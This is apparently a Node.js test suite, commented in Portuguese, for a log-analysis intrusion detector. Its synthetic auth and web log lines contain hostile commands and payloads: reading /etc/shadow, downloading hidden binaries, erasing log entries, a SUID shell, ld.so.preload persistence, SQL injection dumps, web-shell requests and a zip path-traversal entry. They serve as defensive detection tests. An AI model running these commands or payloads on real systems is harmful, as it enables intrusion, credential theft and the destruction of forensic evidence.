import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { gzipSync, crc32 } from 'node:zlib';

/**
 * Logs do sexto juri: chave SSH roubada que apaga o proprio IP do log, zip do
 * /var/log com secure/journal.json/.gz (e barra invertida do PowerShell), sed
 * que ENDURECE o sshd, admin enquadrado por sessao ambigua, rotina de site
 * (busca com SQL, download de ferramenta, plugin do dono), web shell em /media,
 * persistencia e anti-forense sem cobertura, IP do dump do banco como "ruido",
 * contagem de ataques web no funil e falha so no PAM. Cada teste trava uma correcao.
 */
const an = await import('../src/pipeline/analysis.js');
const { classifyCommand, backupName } = await import('../src/security/normalize.js');

async function analyzeFiles(files) {
  const dir = await mkdtemp(join(tmpdir(), 'sentinela-juri6-'));
  const a = an.create({ name: 'juri6', origin: 'upload' });
  for (const [name, content] of files) {
    const p = join(dir, name);
    await writeFile(p, content);
    await an.addServerFile(a, p, { owned: false });
  }
  await an.run(a);
  assert.equal(a.status, 'ready', a.error);
  const o = an.overview(a);
  const archives = an.describe(a).archives;
  await an.remove(a.id);
  await rm(dir, { recursive: true, force: true });
  return { o, archives };
}
const analyze = async (name, lines) => (await analyzeFiles([[name, lines.join('\n')]])).o;
const alert = (o, id) => o.alerts.find((x) => x.rule_id === id);
const actor = (o, ip) => o.actors.find((x) => x.ip === ip);
const rules = (o) => o.alerts.map((x) => x.rule_id);
const SEV = { info: 0, baixa: 1, media: 2, alta: 3, critica: 4 };

const SUDO = (t, user, cmd, tty = 'pts/0') => `Nov 28 ${t} srv-01 sudo:   ${user} : TTY=${tty} ; PWD=/home/${user} ; USER=root ; COMMAND=${cmd}`;
const KEY_LOGIN = (t, pid, user, ip) => [
  `Nov 28 ${t} srv-01 sshd[${pid}]: Accepted publickey for ${user} from ${ip} port 51022 ssh2: ED25519 SHA256:Zx9Yw8Vu7Ts6Rq5Po4Nm3Lk2Jh1Gf0EdCbA9876543`,
  `Nov 28 ${t} srv-01 sshd[${pid}]: pam_unix(sshd:session): session opened for user ${user}(uid=1002) by (uid=0)`,
];

// ─────────── 1. chave roubada: o que admin nao faz tira o teto da sessao ───────────

test('juri 6: login por chave que le o shadow, baixa binario oculto e apaga o PROPRIO IP do auth.log e invasao, nao rotina', async () => {
  const o = await analyze('auth.log', [
    ...KEY_LOGIN('03:10:00', 3101, 'deploy', '203.0.113.77'),
    SUDO('03:10:20', 'deploy', '/usr/bin/cat /etc/shadow'),
    SUDO('03:10:30', 'deploy', '/usr/bin/curl -s http://203.0.113.9/xmr -o /var/tmp/.x'),
    SUDO('03:10:33', 'deploy', '/bin/chmod +x /var/tmp/.x'),
    SUDO('03:10:50', 'deploy', '/usr/bin/crontab -l'),
    SUDO('03:11:00', 'deploy', '/usr/bin/sed -i /203.0.113.77/d /var/log/auth.log'),
  ]);
  const log = alert(o, 'adulteracao-de-log');
  assert.equal(log.severity, 'critica');
  assert.equal(log.raised, 'apagou_o_proprio_rastro');
  assert.match(log.reason, /rastro da própria sessão.*203\.0\.113\.77/);
  assert.equal(alert(o, 'ferramenta-baixada').severity, 'alta');
  assert.ok(!o.alerts.some((x) => x.capped === 'sessao_por_chave'), 'nada rebaixado como rotina de admin');
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(o.assessment.severity, 'critica');
  assert.deepEqual(o.cases[0].entities.access_ips, ['203.0.113.77']);
  assert.equal(actor(o, '203.0.113.77').role, 'invasor');
});

test('juri 6: so ler o shadow e logo baixar, ou so deixar binario escondido em /tmp, tambem tira o teto (caso alto, IP invasor)', async () => {
  const shadow = await analyze('auth.log', [...KEY_LOGIN('03:10:00', 3101, 'deploy', '203.0.113.78'), SUDO('03:10:20', 'deploy', '/usr/bin/cat /etc/shadow'), SUDO('03:10:30', 'deploy', '/usr/bin/curl -s http://203.0.113.9/k -o /tmp/k')]);
  assert.equal(alert(shadow, 'ferramenta-baixada').severity, 'alta');
  assert.equal(shadow.assessment.verdict, 'incidente_confirmado');
  assert.equal(actor(shadow, '203.0.113.78').role, 'invasor');

  const hidden = await analyze('auth.log', [...KEY_LOGIN('03:10:00', 3101, 'deploy', '203.0.113.79'), SUDO('03:10:30', 'deploy', '/bin/chmod +x /tmp/.cache/kw')]);
  assert.equal(alert(hidden, 'ferramenta-baixada').severity, 'alta');
  assert.equal(actor(hidden, '203.0.113.79').role, 'invasor');
});

test('juri 6: rotina de admin por chave (apt, restart, config, conta nova, exporter em /tmp) continua com teto, sem caso', async () => {
  const o = await analyze('auth.log', [
    ...KEY_LOGIN('09:02:11', 2101, 'ana', '198.51.100.20'),
    SUDO('09:03:00', 'ana', '/usr/bin/apt-get upgrade -y'),
    SUDO('09:03:10', 'ana', '/usr/bin/systemctl restart nginx'),
    SUDO('09:04:00', 'ana', '/usr/bin/sed -i s/worker_processes 2/worker_processes 4/ /etc/nginx/nginx.conf'),
    SUDO('09:09:12', 'ana', '/usr/sbin/useradd -m -s /bin/bash bruno'),
    SUDO('09:09:20', 'ana', '/usr/sbin/usermod -aG sudo bruno'),
    SUDO('09:14:02', 'ana', '/usr/bin/cat /var/www/loja/.env'),
    SUDO('09:15:30', 'ana', '/usr/bin/wget https://github.com/prometheus/node_exporter/releases/download/v1.8.2/node_exporter-1.8.2.linux-arm64.tar.gz -O /tmp/ne.tgz'),
    SUDO('09:16:00', 'ana', '/usr/bin/systemctl enable nginx'),
  ]);
  assert.equal(o.cases.length, 0, o.alerts.map((x) => `${x.rule_id}[${x.severity}]`).join(','));
  assert.equal(alert(o, 'ferramenta-baixada').capped, 'sessao_por_chave');
  assert.equal(alert(o, 'grupo-sudo').capped, 'sessao_por_chave');
  assert.equal(actor(o, '198.51.100.20').role, 'legitimo');
  assert.notEqual(o.assessment.verdict, 'incidente_confirmado');
});

// ─────────── 2. zip do /var/log: nada fica de fora em silencio ───────────

/** Zip sem compressao (metodo 0), com os nomes exatamente como dados (barra invertida inclusa). */
function storedZip(entries) {
  const locals = [];
  const cens = [];
  let offset = 0;
  for (const [name, data] of entries) {
    const n = Buffer.from(name);
    const d = Buffer.isBuffer(data) ? data : Buffer.from(data);
    const crc = crc32(d);
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt32LE(crc, 14);
    local.writeUInt32LE(d.length, 18);
    local.writeUInt32LE(d.length, 22);
    local.writeUInt16LE(n.length, 26);
    const cen = Buffer.alloc(46);
    cen.writeUInt32LE(0x02014b50, 0);
    cen.writeUInt16LE(20, 4);
    cen.writeUInt16LE(20, 6);
    cen.writeUInt32LE(crc, 16);
    cen.writeUInt32LE(d.length, 20);
    cen.writeUInt32LE(d.length, 24);
    cen.writeUInt16LE(n.length, 28);
    cen.writeUInt32LE(offset, 42);
    locals.push(local, n, d);
    cens.push(cen, n);
    offset += 30 + n.length + d.length;
  }
  const cd = Buffer.concat(cens);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, cd, end]);
}

const BRUTE = (ip, n, t0 = 10) => Array.from({ length: n }, (_, i) => `Nov 28 06:20:${String(t0 + i).padStart(2, '0')} srv-01 sshd[${8100 + i}]: Failed password for deploy from ${ip} port ${5000 + i} ssh2`);
const ACCEPT = (ip, t = '06:20:41') => `Nov 28 ${t} srv-01 sshd[8199]: Accepted password for deploy from ${ip} port 5099 ssh2`;

test('juri 6: zip do PowerShell (var\\log\\...) com secure sem extensao, journal.json e auth.log.2.gz: tudo lido, o resto listado nas lacunas', async () => {
  const journal = JSON.stringify({ __REALTIME_TIMESTAMP: String(Date.UTC(2026, 10, 28, 7, 0, 0) * 1000), _HOSTNAME: 'srv-01', SYSLOG_IDENTIFIER: 'sshd', _COMM: 'sshd', _PID: '7001', _UID: '0', MESSAGE: 'Failed password for root from 203.0.113.141 port 40000 ssh2' });
  const zip = storedZip([
    ['var\\log\\auth.log', 'Nov 28 08:00:00 srv-01 systemd[1]: Started Daily apt download activities.\n'],
    ['var\\log\\secure', [...BRUTE('203.0.113.61', 20), ACCEPT('203.0.113.61')].join('\n')],
    ['var\\log\\journal.json', journal + '\n'],
    ['var\\log\\auth.log.2.gz', gzipSync([...BRUTE('203.0.113.62', 20, 0).map((l) => l.replace('06:20:', '05:10:')), ACCEPT('203.0.113.62', '05:10:30')].join('\n'))],
    ['var\\log\\wtmp', Buffer.from([0, 1, 2, 3])],
    ['var\\log\\backup.tar.gz', Buffer.from([31, 139, 8, 0])],
  ]);
  const { o, archives } = await analyzeFiles([['varlog.zip', zip]]);
  assert.equal(archives[0].error, null);
  assert.deepEqual(archives[0].skipped, ['var/log/wtmp', 'var/log/backup.tar.gz']);
  const files = o.sources.map((s) => s.file).sort();
  assert.deepEqual(files, ['auth.log', 'auth.log.2', 'journal.json', 'secure']);
  assert.ok(actor(o, '203.0.113.61')?.role === 'invasor', 'o secure (sem extensao) foi lido');
  assert.ok(actor(o, '203.0.113.62')?.role === 'invasor', 'o .gz de dentro do zip foi descompactado');
  assert.ok(actor(o, '203.0.113.141'), 'o journal.json foi lido');
  const gap = o.gaps.find((g) => /fora da analise/.test(g));
  assert.match(gap, /2 arquivo\(s\).*var\/log\/wtmp.*var\/log\/backup\.tar\.gz/);
});

test('juri 6: zip com caminho que sai da pasta e recusado em portugues; .gz enviado direto e descompactado', async () => {
  const bad = storedZip([['..\\..\\etc\\cron.d\\x', 'x'], ['auth.log', 'Nov 28 08:00:00 srv-01 systemd[1]: ok\n']]);
  const { archives } = await analyzeFiles([['ruim.zip', bad], ['outro.log', 'Nov 28 08:00:00 srv-01 systemd[1]: ok\n']]);
  assert.match(archives[0].error, /^zip inválido ou recusado: entrada com caminho perigoso recusada: \.\.\/\.\.\/etc\/cron\.d\/x$/);
  assert.doesNotMatch(archives[0].error, /Malicious/);

  const gz = gzipSync([...BRUTE('203.0.113.63', 20), ACCEPT('203.0.113.63')].join('\n'));
  const { o } = await analyzeFiles([['auth.log.2.gz', gz]]);
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(actor(o, '203.0.113.63').role, 'invasor');
});

// ─────────── 3. endurecer o sshd nao e enfraquecer ───────────

test('juri 6: sshd_config — so alerta quando o valor ESCRITO e yes', async () => {
  const W = (c) => classifyCommand(c)?.type === 'defense.sshd_weakened';
  assert.equal(W('/usr/bin/sed -i s/^#\\?PasswordAuthentication yes/PasswordAuthentication no/ /etc/ssh/sshd_config'), false);
  assert.equal(W("sed -i 's/PermitRootLogin yes/PermitRootLogin prohibit-password/' /etc/ssh/sshd_config"), false);
  assert.equal(W('sed -i s/PasswordAuthentication no/PasswordAuthentication yes/ /etc/ssh/sshd_config'), true);
  assert.equal(W("sed -i 's/^#\\?\\(PermitRootLogin\\).*/\\1 yes/' /etc/ssh/sshd_config"), true);
  assert.equal(W('sed -i s|PermitRootLogin no|PermitRootLogin yes| /etc/ssh/sshd_config'), true);
  assert.equal(W('echo "PermitRootLogin yes" >> /etc/ssh/sshd_config'), true);
  assert.equal(W('/usr/bin/tee -a /etc/ssh/sshd_config.d/99.conf PasswordAuthentication yes'), true);
  assert.equal(W('grep PermitRootLogin yes /etc/ssh/sshd_config'), false);

  const o = await analyze('auth.log', [
    'Nov 28 09:02:11 srv-01 sshd[2101]: Accepted password for ana from 198.51.100.20 port 51022 ssh2',
    SUDO('09:03:02', 'ana', '/usr/bin/sed -i s/^#\\?PasswordAuthentication yes/PasswordAuthentication no/ /etc/ssh/sshd_config'),
    SUDO('09:03:10', 'ana', '/usr/bin/systemctl reload ssh'),
  ]);
  assert.ok(!rules(o).includes('ssh-config-enfraquecida'), rules(o).join(','));
  assert.equal(o.cases.length, 0);
});

// ─────────── 4. admin enquadrado por sessao ambigua ───────────

test('juri 6: invasor deixa a sessao de deploy aberta e o admin entra por chave como deploy: o IP do escritorio fica suspeito, sem bloqueio', async () => {
  const o = await analyze('auth.log', [
    ...BRUTE('203.0.113.90', 20).map((l) => l.replace('06:20:', '02:10:')),
    'Nov 28 02:10:41 srv-01 sshd[9199]: Accepted password for deploy from 203.0.113.90 port 5099 ssh2',
    'Nov 28 02:10:41 srv-01 sshd[9199]: pam_unix(sshd:session): session opened for user deploy(uid=1002) by (uid=0)',
    SUDO('02:11:30', 'deploy', '/usr/bin/curl -s http://203.0.113.9/i.sh -o /tmp/i.sh'),
    ...KEY_LOGIN('09:00:05', 9300, 'deploy', '198.51.100.20'),
    SUDO('09:01:10', 'deploy', '/usr/bin/systemctl restart loja', 'pts/1'),
    SUDO('09:01:40', 'deploy', '/usr/bin/cat /srv/loja/.env', 'pts/1'),
  ]);
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  const c = o.cases[0];
  assert.deepEqual(c.entities.access_ips, ['203.0.113.90']);
  assert.ok(!c.entities.ips.includes('198.51.100.20'), 'fora da lista que vira "ufw deny"');
  assert.deepEqual(c.entities.ambiguous_ips, ['198.51.100.20']);
  const admin = actor(o, '198.51.100.20');
  assert.equal(admin.role, 'suspeito');
  assert.match(admin.suspect_why, /duas sessões abertas ao mesmo tempo.*confirme com o dono da conta/);
  assert.equal(actor(o, '203.0.113.90').role, 'invasor');
});

// ─────────── 5. rotina de site ───────────

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36';
const W = (ip, t, req, st, bytes) => `${ip} - - [28/Nov/2026:${t} +0000] "${req} HTTP/1.1" ${st} ${bytes} "-" "${UA}"`;

test('juri 6: busca com UNION SELECT, download de ferramenta e plugin instalado pelo dono nao abrem caso', async () => {
  const OWNER = '198.51.100.20';
  const o = await analyze('access.log', [
    W(OWNER, '09:00:01', 'GET /wp-login.php', 200, 4120),
    W(OWNER, '09:00:09', 'POST /wp-login.php', 302, 0),
    W(OWNER, '09:00:10', 'GET /wp-admin/', 200, 51230),
    W(OWNER, '09:01:00', 'GET /wp-admin/plugin-install.php?tab=upload', 200, 30120),
    W(OWNER, '09:01:30', 'POST /wp-admin/update.php?action=upload-plugin', 200, 8120),
    W(OWNER, '09:01:36', 'GET /wp-content/plugins/formulario-contato/admin/config.php', 200, 2210),
    W(OWNER, '09:01:50', 'POST /wp-content/plugins/formulario-contato/admin/config.php', 200, 310),
    W(OWNER, '09:01:55', 'POST /wp-content/plugins/formulario-contato/admin/config.php', 200, 310),
    W(OWNER, '09:02:02', 'POST /wp-content/plugins/formulario-contato/admin/config.php', 200, 312),
    W('192.0.2.31', '09:03:00', 'GET /busca?q=como+usar+UNION+SELECT+no+postgres', 200, 18220),
    W('192.0.2.32', '09:03:10', 'GET /busca?q=curl+%7C+bash+%C3%A9+seguro%3F', 200, 17110),
    W('192.0.2.34', '09:04:00', 'GET /downloads/backup-tool-2.1.tar.gz', 200, 8812004),
    W('192.0.2.36', '09:05:00', 'GET /wp-content/uploads/2026/11/planilha-site-2026.zip', 200, 2048000),
  ]);
  assert.equal(o.cases.length, 0, o.alerts.map((x) => `${x.rule_id}[${x.severity}]`).join(','));
  assert.ok(!rules(o).includes('web-exfiltracao'));
  const search = o.alerts.filter((x) => x.rule_id === 'web-exploracao-com-sucesso');
  assert.equal(search.length, 2);
  assert.ok(search.every((x) => x.severity === 'baixa' && x.capped === 'texto_de_busca'));
  assert.equal(alert(o, 'web-shell-plugin').capped, 'dono_do_painel');
  assert.ok(!o.alerts.some((x) => SEV[x.severity] >= SEV.alta));
  assert.notEqual(o.assessment.verdict, 'incidente_confirmado');
});

test('juri 6: SQLi de verdade no ?q= com resposta de megabytes continua critica; dump de verdade continua exfiltracao', async () => {
  const o = await analyze('access.log', [W('203.0.113.130', '10:00:00', "GET /busca?q=x%27%20UNION%20SELECT%20login,senha%20FROM%20clientes--", 200, 2_400_000)]);
  assert.equal(alert(o, 'web-exploracao-com-sucesso').severity, 'critica');
  for (const n of ['backup.sql.gz', 'db_dump.tar.gz', 'loja.sql', 'site-backup.zip', 'backup-2026-11-24.tar.gz', 'backup_2026.11.24.zip']) assert.equal(backupName(n), true, n);
  for (const n of ['backup-tool-2.1.tar.gz', 'planilha-site-2026.zip', 'export-full.zip', 'catalogo.zip', 'node_exporter-1.8.2.tar.gz']) assert.equal(backupName(n), false, n);
});

// ─────────── 6. web shell em pasta de midia ───────────

test('juri 6: foto do perfil que vira .phtml em /media recebendo ?x=id e ?x=cat /etc/shadow e web shell provado', async () => {
  const ip = '203.0.113.123';
  const o = await analyze('access.log', [
    W(ip, '10:09:00', 'POST /perfil/foto', 200, 312),
    W(ip, '10:09:05', 'GET /media/perfil/avatar_991.phtml?x=id', 200, 54),
    W(ip, '10:09:09', 'GET /media/perfil/avatar_991.phtml?x=cat+/etc/shadow', 200, 1290),
  ]);
  assert.equal(alert(o, 'web-shell').severity, 'critica');
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(actor(o, ip).role, 'invasor');
  // imagem comum na mesma pasta nao e nada
  const ok = await analyze('access.log', [W('198.51.100.5', '10:00:00', 'GET /media/perfil/avatar_991.jpg?v=2', 200, 4000), W('198.51.100.5', '10:00:01', 'GET /images/thumb.php?src=fotos/a.jpg&w=100', 200, 3000)]);
  assert.equal(ok.alerts.length, 0, rules(ok).join(','));
});

// ─────────── 7. persistencia e anti-forense ───────────

test('juri 6: SUID no bash copiado, servico novo do systemd, ld.so.preload, rm do log, rsyslog parado e historico em /dev/null', async () => {
  const o = await analyze('auth.log', [
    ...KEY_LOGIN('03:10:00', 3101, 'deploy', '203.0.113.77'),
    SUDO('03:10:30', 'deploy', '/bin/cp /bin/bash /var/tmp/.font-cache'),
    SUDO('03:10:35', 'deploy', '/bin/chmod 4755 /var/tmp/.font-cache'),
    SUDO('03:11:10', 'deploy', '/usr/bin/tee /etc/systemd/system/dbus-helper.service'),
    SUDO('03:11:15', 'deploy', '/usr/bin/systemctl enable --now dbus-helper.service'),
    SUDO('03:11:40', 'deploy', '/usr/bin/tee -a /etc/ld.so.preload'),
    SUDO('03:12:05', 'deploy', '/bin/rm /var/log/auth.log.1'),
    SUDO('03:12:09', 'deploy', '/usr/bin/systemctl stop rsyslog'),
    SUDO('03:12:12', 'deploy', '/bin/ln -sf /dev/null /root/.bash_history'),
  ]);
  for (const id of ['shell-com-suid', 'servico-systemd-criado', 'ld-so-preload', 'adulteracao-de-log', 'registro-desligado']) {
    assert.equal(alert(o, id)?.severity, 'alta', `${id}: ${o.alerts.map((x) => `${x.rule_id}[${x.severity}]`).join(',')}`);
  }
  assert.equal(o.assessment.verdict, 'incidente_confirmado');
  assert.equal(actor(o, '203.0.113.77').role, 'invasor');
  const t = (c) => classifyCommand(c)?.type ?? null;
  assert.equal(t('/bin/rm /var/log/auth.log.1'), 'defense.log_tamper');
  assert.equal(t('/bin/ln -sf /dev/null /root/.bash_history'), 'defense.log_tamper');
  assert.equal(t('cp /bin/bash /usr/local/bin/x && chmod u+s /usr/local/bin/x'), 'privesc.suid_shell');
  // rotina: nada disso casa
  assert.equal(t('grep rm /var/log/syslog'), null);
  assert.equal(t('chmod g+s /srv/compartilhado'), null);
  assert.equal(t('chmod 2775 /srv/www'), null);
  assert.equal(t('systemctl restart rsyslog'), null);
  assert.equal(t('cat /etc/ld.so.preload'), null);
  assert.equal(t('systemctl enable nginx'), 'persistence.service_enable');
  const admin = await analyze('auth.log', ['Nov 28 09:00:00 srv-01 sshd[2101]: Accepted password for ana from 198.51.100.20 port 51022 ssh2', SUDO('09:01:00', 'ana', '/usr/bin/systemctl enable nginx'), SUDO('09:02:00', 'ana', '/usr/bin/systemctl restart rsyslog')]);
  assert.equal(admin.cases.length, 0, rules(admin).join(','));
  assert.ok(!rules(admin).includes('servico-systemd-criado'));
});

// ─────────── 8 e 9. IP do dump do banco e invasor; ataques web no funil ───────────

test('juri 6: IP que tirou o banco por SQLi (caso critico) e invasor, nao ruido; o funil conta os ataques web a parte', async () => {
  const o = await analyze('access.log', [
    W('203.0.113.120', '10:00:01', 'GET /produto.php?id=7', 200, 5120),
    W('203.0.113.120', '10:00:09', 'GET /produto.php?id=7%27%20UNION%20SELECT%20login,senha_hash,email,4,5%20FROM%20clientes--%20-', 200, 1843302),
    W('198.51.100.7', '10:01:00', 'GET /', 200, 9000),
    W('198.51.100.8', '10:02:00', 'GET /.env', 404, 150),
  ]);
  assert.equal(o.cases[0].severity, 'critica');
  assert.deepEqual(o.cases[0].entities.access_ips, ['203.0.113.120']);
  assert.equal(actor(o, '203.0.113.120').role, 'invasor');
  assert.equal(o.funnel.web_attacks, 2, 'o UNION SELECT e a sonda do /.env');
  assert.equal(o.funnel.security_events, 0, 'security_events nao muda: o web fica fora');
});
